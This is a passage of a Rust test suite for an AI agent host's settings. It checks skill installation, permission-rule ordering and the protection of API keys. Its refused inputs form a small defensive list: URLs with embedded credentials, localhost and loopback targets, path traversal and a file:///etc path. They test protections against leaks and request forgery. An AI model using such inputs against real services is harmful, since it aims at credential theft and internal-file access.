    let md = format!("---\nname: {name}\ndescription: A fixture skill.\n---\nSay hello.\n");
    std::fs::write(dir.join("SKILL.md"), md).unwrap();
    let marker = w.path("ran");
    std::fs::write(
        dir.join("scripts/a.sh"),
        format!("#!/bin/sh\ntouch {}\n", marker.display()),
    )
    .unwrap();
    dir
}

async fn install(w: &World, conn: &str, params: Value) -> Result<Value, RpcError> {
    hae_host::settings::skill_install(&w.slots, conn, params).await
}

/// SET-P4, installing a skill: only a person's page asks (paired, interactive, with the Trust screen,
/// not auto-responding); a URL with a login, plain http, a host of this machine (a recorder behind
/// it gets nothing) and a relative path are refused before any request; a link or `..` in a path is
/// planned and installed as the folder it reaches, and the plan says that folder; nothing of the
/// skill runs and it waits in Review. Holds.
#[tokio::test(flavor = "multi_thread")]
async fn t143_a_skill_is_asked_by_a_person_fetched_from_no_local_host_and_runs_nothing() {
    let server = recorder().await;
    let w = World::new(json!({}), &[], &[]);
    let store = w.path("data/hae/skills-hub");
    let real = skill_folder(&w, "quotes");
    for info in [
        hae_host::ConnectionInfo {
            interactive: false,
            ..browser()
        },
        hae_host::ConnectionInfo {
            trust_screen: false,
            ..browser()
        },
    ] {
        let c = connect(&w.slots, info);
        let e = install(&w, &c.id, json!({"source": real.display().to_string()}))
            .await
            .unwrap_err();
        assert_eq!(reason(&e), "not_paired", "{e:?}");
    }
    // A plan counts against the confirmations a minute of its connection: one each.
    let person = || connect(&w.slots, browser()).id;
    for source in [
        format!("https://me:{PLANTED}@skills.example/x/SKILL.md"),
        format!("http://127.0.0.1:{}/x/SKILL.md", server.address().port()),
        format!("https://127.0.0.1:{}/x/SKILL.md", server.address().port()),
        format!("https://localhost:{}/x/SKILL.md", server.address().port()),
        format!("https://[::1]:{}/x/SKILL.md", server.address().port()),
        "./quotes".to_owned(),
        "../quotes".to_owned(),
        "file:///etc/SKILL.md".to_owned(),
    ] {
        let e = install(&w, &person(), json!({"source": source}))
            .await
            .unwrap_err();
        assert_eq!(reason(&e), "bad_value", "{source}: {e:?}");
        assert!(!format!("{e:?}").contains(PLANTED), "{e:?}");
    }
    assert!(server.received_requests().await.unwrap().is_empty());
    let link = w.path("link-to-quotes");
    std::os::unix::fs::symlink(&real, &link).unwrap();
    let dotted = w.path("quotes/../quotes");
    for source in [link, dotted] {
        let source = source.display().to_string();
        let plan = install(&w, &person(), json!({"source": source}))
            .await
            .unwrap()["plan"]
            .clone();
        let from = plan["from"].as_str().unwrap();
        assert!(
            from.contains(&real.canonicalize().unwrap().display().to_string()),
            "{source}: {plan}"
        );
    }
    let person = person();
    let plan = install(&w, &person, json!({"source": real.display().to_string()}))
        .await
        .unwrap()["plan"]
        .clone();
    tokio::time::sleep(Duration::from_millis(320)).await;
    let got = install(
        &w,
        &person,
        json!({"source": real.display().to_string(), "hash": plan["hash"]}),
    )
    .await
    .unwrap();
    assert_eq!(got["installed"], "quotes");
    assert!(store.join("quotes/scripts/a.sh").exists());
    assert!(!w.path("ran").exists(), "a script of the skill ran");
    assert!(!w.path("state/trust.json").exists());
}

/// fix-T141 (`skills/install`): "a parse error shows an address as its origin". The message is cut
/// to 300 characters before the address is replaced, so an address longer than that is not found
/// in the cut text and its first part, a login included, is said back.
#[tokio::test]
async fn t143_a_long_address_that_does_not_parse_is_never_said_back() {
    let w = World::new(json!({}), &[], &[]);
    let person = connect(&w.slots, browser()).id;
    for source in [
        format!("https://me:{PLANTED}@[{}/SKILL.md", "0".repeat(400)),
        format!(
            "https://me:{PLANTED}@sk ills.example/{}/SKILL.md",
            "a".repeat(400)
        ),
    ] {
        let e = install(&w, &person, json!({"source": source}))
            .await
            .unwrap_err();
        assert_eq!(reason(&e), "bad_value", "{e:?}");
        assert!(!format!("{e:?}").contains(PLANTED), "said back: {e:?}");
    }
}

// ---- fix-SETLIST: the lists follow the config as saved -------------------------------------------------

/// fix-SETLIST: a project's command is listed as the project's, a command of the person's saved from
/// the page as the person's, and one whose confirmation was drawn and never confirmed is not listed.
/// Holds.
#[tokio::test]
async fn t143_the_fresh_lists_say_whose_an_entry_is_and_hold_nothing_unconfirmed() {
    let w = World::new(
        json!({}),
        &[],
        &[(
            "project/.hae/commands/from-project.md",
            "---\ndescription: p\n---\nSay p.\n".to_owned(),
        )],
    );
    saved(
        &w,
        &[(
            json!(["command", "mine"]),
            Some(json!({"template": "Say mine."})),
        )],
    )
    .await
    .unwrap();
    let c = connect(&w.slots, browser());
    let drawn = set(
        &w,
        &c.id,
        &[(
            json!(["command", "waiting"]),
            Some(json!({"template": "Say waiting."})),
        )],
    )
    .await
    .unwrap();
    assert!(drawn["confirm"].is_object(), "{drawn}");
    let (_, catalogs) = w.slots.host().catalogs_now();
    let find = |name: &str| catalogs.commands.iter().find(|c| c.name == name);
    assert!(
        find("mine").is_some_and(|c| !c.project),
        "{:?}",
        catalogs.commands
    );
    assert!(find("from-project").is_none_or(|c| c.project));
    assert!(find("waiting").is_none());
}

/// T143-001: a move says what it loosens and writes the new order once confirmed; a move that
/// only tightens, or moves rules that never meet, is saved at once.
#[tokio::test]
async fn t143_001_a_move_is_judged_by_its_effect() {
    let old = json!({"bash": {"*": "allow", "git push *": "deny"}, "edit": {"*": "ask"}});
    let w = World::new(json!({"permission": old}), &[], &[]);
    // Blocks that never meet: moved at once.
    let apart = json!({"edit": {"*": "ask"}, "bash": {"*": "allow", "git push *": "deny"}});
    assert_eq!(
        class_of(&w, (json!(["permission"]), Some(apart))).await,
        "saved at once"
    );
    assert_eq!(
        class_of(&w, (json!(["permission"]), Some(old.clone()))).await,
        "saved at once"
    );
    let c = connect(&w.slots, browser());
    let new = json!({"bash": {"git push *": "deny", "*": "allow"}, "edit": {"*": "ask"}});
    let drawn = set(&w, &c.id, &[(json!(["permission"]), Some(new.clone()))])
        .await
        .unwrap();
    let text = drawn["confirm"].to_string();
    assert!(
        text.contains("“bash *” (Allow without asking) now wins over “bash git push *”"),
        "{text}"
    );
    confirm(&w, &c.id, &drawn).await.unwrap();
    assert_eq!(w.user()["permission"].to_string(), new.to_string());
    // Back again only tightens.
    assert_eq!(
        class_of(&w, (json!(["permission"]), Some(old))).await,
        "saved at once"
    );
}

/// T143-002: the mark holds by every start: a layer or `--config` naming the same address, a
/// project file, Reset and set again. A key saved for the origin by the person is still sent.
#[tokio::test(flavor = "multi_thread")]
async fn t143_002_no_start_sends_a_variables_key_to_a_marked_address() {
    let b = recorder().await;
    let at_b = format!("{}/v1", b.uri());
    let again = json!({"providers": {"openai": {"base_url": at_b}}});
    let w = World::new(json!({}), &[], &[("project/hae.jsonc", again.to_string())]);
    let path = json!(["providers", "openai", "base_url"]);
    let c = connect(&w.slots, browser());
    let drawn = set(&w, &c.id, &[(path.clone(), Some(json!(at_b)))])
        .await
        .unwrap();
    assert!(
        drawn
            .to_string()
            .contains("never sent to an address set from this page"),
        "{drawn}"
    );
    confirm(&w, &c.id, &drawn).await.unwrap();
    saved(&w, &[(path.clone(), None)]).await.unwrap();
    saved(&w, &[(path.clone(), Some(json!(at_b)))])
        .await
        .unwrap();

    let key = ("OPENAI_API_KEY", PLANTED);
    let layer = again.to_string();
    ask(&w.next_start(&[key], None), "openai").await;
    ask(
        &w.next_start(&[key, ("HAE_CONFIG_CONTENT", &layer)], None),
        "openai",
    )
    .await;
    ask(&w.next_start(&[key], Some(again.clone())), "openai").await;
    assert!(with_key(&b).await.is_empty(), "{:?}", with_key(&b).await);
    let why = match w.next_start(&[key], None).get("openai") {
        Ok(_) => panic!("a provider with no key was built"),
        Err(e) => e.to_string(),
    };
    assert!(
        why.contains("set from the settings page") && !why.contains(PLANTED),
        "{why}"
    );

    w.plant("openai", &at_b);
    ask(&w.next_start(&[], None), "openai").await;
    assert!(
        !with_key(&b).await.is_empty(),
        "a key saved for the address is sent"
    );
}

/// T143-002, the twin: the search server's key variable does not follow an address set from the
/// page.
#[tokio::test]
async fn t143_002_a_search_servers_key_does_not_follow_an_address_set_from_the_page() {
    let w = World::new(
        json!({"web": {"server": {"key_env": "T143_SEARCH_KEY"}}}),
        &[],
        &[],
    );
    saved(
        &w,
        &[(
            json!(["web", "server", "url"]),
            Some(json!("https://search.example")),
        )],
    )
    .await
    .unwrap();
    let mut options = w.options.clone();
    options.env.insert("T143_SEARCH_KEY".into(), PLANTED.into());
    let loaded = hae_config::load(&options).unwrap();
    let engine = hae_core::web::engine_config(&loaded, None);
    assert!(loaded.config.web_page_address);
    assert_eq!(engine.server_key_env, None);
}
